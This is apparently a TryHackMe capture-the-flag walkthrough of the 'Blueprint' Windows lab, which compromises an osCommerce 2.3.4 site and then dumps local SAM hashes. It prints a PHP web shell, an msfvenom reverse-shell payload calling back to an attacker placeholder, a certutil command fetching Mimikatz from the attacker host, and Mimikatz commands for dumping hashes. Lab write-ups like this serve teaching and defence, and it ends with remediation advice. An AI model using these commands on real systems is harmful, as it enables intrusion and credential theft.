# Blueprint — TryHackMe Walkthrough

A walkthrough of the **Blueprint** room on TryHackMe, covering Windows network reconnaissance, web directory enumeration, identification of a vulnerable **osCommerce 2.3.4** installation, exploitation through a modified Python proof of concept, and Windows privilege compromise through a generated x86 Meterpreter payload. The report also demonstrates post-exploitation credential auditing by extracting local SAM hashes with Mimikatz and cracking a lab account hash.

The target exposes several Windows and web services, including HTTP, HTTPS, SMB-related ports, MySQL, and an Apache/PHP-based osCommerce application. Directory listing reveals `oscommerce-2.3.4`. The report adapts Exploit-DB **44374** to upload a PHP command shell into the application installation path. After validating command execution, the same upload mechanism is used to place and execute a Windows x86 reverse-shell payload. The resulting session runs as `NT AUTHORITY\SYSTEM`. The report then retrieves the root flag and uses Mimikatz to inspect local SAM hashes.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, payload callback details, credentials, hashes, and flags are lab-specific. Sensitive credentials and hash values are intentionally not repeated in this public write-up.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Blueprint |
| Difficulty | Easy |
| Operating System | Windows 7 Enterprise SP1 (identified in the Nmap output) |
| Machine Type | Windows Boot2Root |
| Primary Services | HTTP (80), HTTPS (443), SMB/NetBIOS (135/139/445), MySQL (3306), HTTP (8080) |
| Web Application | osCommerce 2.3.4 |
| Web Stack Evidence | Apache 2.4.23, OpenSSL 1.0.2h, PHP 5.6.28 |
| Initial Vulnerability | osCommerce 2.3.4 install/configuration endpoint exploitation |
| Exploit Reference | Exploit-DB 44374 |
| Initial Access | PHP command shell followed by Windows x86 reverse shell |
| Execution Context | `NT AUTHORITY\SYSTEM` |
| Post-Exploitation | SAM hash extraction with Mimikatz |
| Final Access | SYSTEM |

## Scope

The assessment covers the target's exposed TCP services, web directory listing, identification of the osCommerce 2.3.4 application, adaptation and execution of the Exploit-DB 44374 proof of concept, PHP command-shell upload, Windows x86 reverse-shell delivery, SYSTEM-level access verification, root-flag retrieval, and post-exploitation inspection of local account hashes.

## Objectives

- Enumerate exposed ports and identify services and versions.
- Inspect the HTTP and HTTPS web services.
- Discover the `oscommerce-2.3.4` directory through directory listing.
- Identify the deployed osCommerce version.
- Review Exploit-DB 44374 and adapt the Python proof of concept to the target.
- Configure the exploit's base and target URLs.
- Upload a PHP command shell and validate command execution.
- Transfer a Windows x86 executable through the same vulnerable application path.
- Establish a reverse shell and verify the `NT AUTHORITY\SYSTEM` context.
- Retrieve the root flag.
- Transfer and execute Mimikatz for authorized lab credential auditing.
- Inspect local SAM hashes and demonstrate hash-cracking analysis.

## Skills & Tools

`Nmap` · `Web Enumeration` · `Directory Listing` · `osCommerce` · `Exploit-DB 44374` · `Python` · `PHP` · `Apache` · `Netcat` · `Metasploit` · `msfvenom` · `Windows Reverse Shell` · `Windows Enumeration` · `Mimikatz` · `SAM` · `NTLM` · `Hashcat`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify Windows services and web stack
        |
        v
Discover oscommerce-2.3.4 directory listing
        |
        v
Identify osCommerce 2.3.4
        |
        v
Review Exploit-DB 44374
        |
        v
Modify Python proof of concept
        |
        v
Upload PHP command shell
        |
        v
Validate command execution through browser
        |
        v
Generate Windows x86 reverse-shell executable
        |
        v
Upload executable using vulnerable application path
        |
        v
Trigger payload and receive reverse shell
        |
        v
Verify NT AUTHORITY\SYSTEM
        |
        v
Retrieve root.txt
        |
        v
Transfer and execute Mimikatz
        |
        v
Inspect local SAM hashes
        |
        v
Crack lab hash for account-password demonstration
```

## Walkthrough

### 1. Network Reconnaissance

Start with a service and version scan:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies a Windows host with multiple exposed services. The most relevant web services are on ports `80`, `443`, and `8080`. The scan also identifies SMB/NetBIOS-related services and a MySQL/MariaDB service.

| Port | Service | Observation |
|---|---|---|
| 80 | HTTP | Microsoft IIS 7.5 reported by the scan |
| 135 | MSRPC | Microsoft Windows RPC |
| 139 | NetBIOS-SSN | Windows file and printer sharing |
| 443 | HTTPS | Apache 2.4.23, OpenSSL 1.0.2h, PHP 5.6.28 |
| 445 | SMB | Microsoft Windows networking |
| 3306 | MySQL | MariaDB; authentication required |
| 8080 | HTTP | Apache/PHP web application |
| 49152+ | MSRPC | Additional Windows RPC endpoints |

The Nmap output provides the initial service map and identifies the web stack and operating-system information used to guide enumeration.

![Blueprint walkthrough evidence 01](assets/blueprint-stage-01.png)

![Blueprint walkthrough evidence 02](assets/blueprint-stage-02.png)

### 2. Web Directory Enumeration

Browse the web service and enumerate its exposed directories. The report discovers a directory listing for:

```text
/oscommerce-2.3.4/
```

The directory contains the `catalog/` and `docs/` folders. The version-specific directory name identifies the deployed application as **osCommerce 2.3.4**.

The listing is significant because it exposes application structure and provides a path to the installation-related functionality used in the next stage.

![Blueprint walkthrough evidence 03](assets/blueprint-stage-03.png)

### 3. Identify and Review the osCommerce Exploit

The report references the following proof of concept:

[Exploit-DB 44374 — osCommerce 2.3.4](https://www.exploit-db.com/exploits/44374)

The original Python script is adapted for the target environment. The report highlights the command-execution portion of the script and explains that functions such as `shell_exec`, `exec`, or `passthru` can be used by a PHP command shell.

The exploit configuration must be updated to match the target application URL and the correct application base path. The report also changes the script so that it retrieves a separate PHP shell file from the attacking machine rather than embedding the command handler directly.

![Blueprint walkthrough evidence 04](assets/blueprint-stage-04.png)

### 4. Prepare the PHP Command Shell

The report creates a small PHP command handler named `shell.php`. Its purpose is to execute a command supplied through the `cmd` query parameter:

```php
<?php
echo shell_exec($_GET['cmd']);
?>
```

This file is used only as a lab proof of concept to confirm that the vulnerable application path can write and serve attacker-controlled PHP content. A publicly accessible command-execution script is highly dangerous and must never be left on a production server.

![Blueprint walkthrough evidence 05](assets/blueprint-stage-05.png)

### 5. Start a Temporary HTTP Server

Host the required script from the attacking machine so the exploit can retrieve it. The report shows a Python HTTP server listening on port `80`:

```bash
python3 -m http.server 80
```

The document also shows Python's `SimpleHTTPServer` form. On Python 3, use `python3 -m http.server`.

Keep the server running while the exploit downloads the PHP file.

![Blueprint walkthrough evidence 06](assets/blueprint-stage-06.png)

The report includes an additional server-startup screenshot using the alternate Python HTTP server command:

![Blueprint walkthrough evidence 07](assets/blueprint-stage-07.png)

### 6. Execute the Modified Exploit and Upload `shell.php`

Run the modified exploit script:

```bash
python3 exploit.py
```

The report shows the script returning a URL under the osCommerce installation path. Opening the generated URL triggers the vulnerable installation/configuration functionality and causes the PHP command shell to be placed under the application directory.

The resulting directory listing includes `shell.php`, confirming that the file was written to the target.

![Blueprint walkthrough evidence 08](assets/blueprint-stage-08.png)

### 7. Validate PHP Command Execution

Open the uploaded PHP command handler and pass a basic command through the `cmd` parameter. The report uses `whoami` to validate that commands are executed by the server:

```text
https://<TARGET_IP>/oscommerce-2.3.4/catalog/install/includes/shell.php?cmd=whoami
```

Use the exact scheme and port corresponding to the application instance discovered during enumeration. The report shows the command response in the browser.

This confirms that the uploaded PHP file can execute operating-system commands in the web application's security context.

![Blueprint walkthrough evidence 09](assets/blueprint-stage-09.png)

### 8. Generate a Windows x86 Reverse-Shell Executable

After validating command execution, the report moves from the PHP command shell to a Windows executable payload. It uses `msfvenom` to generate an x86 reverse-shell executable:

```bash
msfvenom -p windows/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=<CALLBACK_PORT> \
  -f exe -a x86 --platform windows \
  -o shell1-x86.exe
```

The callback IP and port must match the listener configured on the attacking machine. The screenshot records the generated executable and its payload architecture.

![Blueprint walkthrough evidence 10](assets/blueprint-stage-10.png)

### 9. Update the Exploit to Deliver the Windows Payload

The report modifies the Python exploit again so that it downloads the generated Windows executable rather than the PHP command-shell file. This reuses the same vulnerable application behavior to place the executable on the target.

The exploit is then run again to expose the activation URL. The report's screenshots show the updated script and the executable delivery stage.

![Blueprint walkthrough evidence 11](assets/blueprint-stage-11.png)

![Blueprint walkthrough evidence 12](assets/blueprint-stage-12.png)

### 10. Start a Netcat Listener

Start a listener on the port configured in the Windows reverse-shell payload:

```bash
nc -nvlp <CALLBACK_PORT>
```

The report's example listener uses port `9001`. Keep the listener active while triggering the uploaded executable.

![Blueprint walkthrough evidence 13](assets/blueprint-stage-13.png)

### 11. Trigger the Uploaded Executable

Run the modified exploit script again and open the activation URL it prints. This triggers the target to retrieve or execute the uploaded Windows payload, depending on the exploit configuration.

The report shows the generated URL and the updated Python script used for this stage.

![Blueprint walkthrough evidence 14](assets/blueprint-stage-14.png)

![Blueprint walkthrough evidence 15](assets/blueprint-stage-15.png)

### 12. Confirm the Windows Reverse Shell

When the executable runs, the Netcat listener receives a connection from the target. Verify the current identity:

```cmd
whoami
```

The report confirms:

```text
nt authority\system
```

This demonstrates that the payload achieved SYSTEM-level execution on the Windows host.

![Blueprint walkthrough evidence 16](assets/blueprint-stage-16.png)

### 13. Retrieve the Root Flag

The report navigates to the Administrator desktop and reads the root flag:

```cmd
cd C:\Users\Administrator\Desktop
type root.txt.txt
```

The screenshot shows the flag file and its contents. The flag value is intentionally omitted from this public README.

![Blueprint walkthrough evidence 17](assets/blueprint-stage-17.png)

## Post-Exploitation — NTLM Hash Review

### 14. Transfer Mimikatz to the Target

The report continues with local credential auditing. It hosts `mimikatz32.exe` on the attacking machine and transfers it to the target using `certutil`:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>:80/mimikatz32.exe mimikatz32.exe
```

Verify that the executable was downloaded:

```cmd
dir
```

The screenshot shows the download completing and the executable appearing on the Administrator desktop.

Only use credential-dumping tools in an explicitly authorized lab or assessment. In a real engagement, handle all recovered hashes as sensitive authentication material.

![Blueprint walkthrough evidence 18](assets/blueprint-stage-18.png)

### 15. Inspect Local SAM Hashes with Mimikatz

Run Mimikatz and enable the required debug privilege before requesting local SAM data:

```text
mimikatz.exe
privilege::debug
lsadump::sam
```

The report shows Mimikatz returning local account information, including NTLM hash material for built-in and lab accounts. Hash values are deliberately not reproduced in this public write-up.

![Blueprint walkthrough evidence 19](assets/blueprint-stage-19.png)

### 16. Review the Cracked NTLM Hash

The final screenshot shows a hash-cracking result for one of the extracted lab account hashes. This demonstrates the risk of weak local account passwords: once an NTLM hash is obtained, an attacker may be able to recover the corresponding password through offline guessing.

Do not publish recovered passwords or reuse them outside the isolated lab. In a real assessment, report the exposure and recommend password rotation and stronger authentication controls.

![Blueprint walkthrough evidence 20](assets/blueprint-stage-20.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Exposed directory listing for osCommerce | Medium | Reveals application paths, files, and version information |
| Vulnerable osCommerce 2.3.4 installation path | High | Exposes an application attack surface that can be abused to place executable content |
| PHP command shell uploaded to the web application | Critical | Enables remote operating-system command execution |
| Windows executable delivery through the vulnerable application path | Critical | Provides a route from web exploitation to an interactive Windows shell |
| Reverse shell executes as `NT AUTHORITY\SYSTEM` | Critical | Results in full compromise of the Windows host |
| Local SAM hash material accessible after compromise | High | Exposes password hashes for offline cracking and credential reuse attempts |
| Weak lab account password recovered from an NTLM hash | High | Demonstrates the impact of weak local credentials |

## Remediation Recommendations

- Upgrade or remove the vulnerable osCommerce installation; do not expose unsupported application versions.
- Remove public directory listing from all web directories.
- Remove or protect installation and configuration paths after deployment.
- Ensure the web server cannot write executable PHP files into application directories.
- Store uploads outside the web root and disable script execution in upload locations.
- Apply strict allow-list validation to uploaded file types and content.
- Avoid using shell execution functions with user-controlled input.
- Run the web application under a dedicated, low-privilege service account.
- Restrict outbound network access from the web server to reduce reverse-shell and payload-download opportunities.
- Segment administrative services such as SMB, RDP, and MySQL from untrusted networks.
- Patch the Windows operating system and all exposed services.
- Remove unnecessary services and restrict database access to trusted hosts.
- Use Windows Defender or an equivalent endpoint protection platform and monitor suspicious executable downloads and process creation.
- Protect local credential stores and restrict access to SAM and related registry hives.
- Use unique, high-entropy passwords and disable or rename unnecessary local accounts where appropriate.
- Rotate credentials after suspected compromise and review for persistence, unauthorized accounts, scheduled tasks, and services.

## References

- [TryHackMe — Blueprint](https://tryhackme.com/room/blueprint)
- [Exploit-DB 44374 — osCommerce 2.3.4](https://www.exploit-db.com/exploits/44374)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)
- [msfvenom Documentation](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
- [Mimikatz](https://github.com/gentilkiwi/mimikatz)
- [Microsoft — Windows Security Accounts Manager](https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/security-account-manager)
- [Hashcat](https://hashcat.net/hashcat/)

---

*All 20 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap service scan, additional Nmap/OS evidence, osCommerce directory listing, Exploit-DB proof-of-concept source, PHP command-shell code, Python HTTP server, alternate HTTP server, exploit activation URL, uploaded shell file listing, browser command execution, x86 payload generation, modified exploit script, Netcat listener, exploit activation URL for the executable, second modified script view, SYSTEM reverse shell, root flag evidence, Mimikatz transfer, SAM hash output, and cracked hash result. Commands use placeholders for target and callback addresses; passwords and hash values are omitted.*
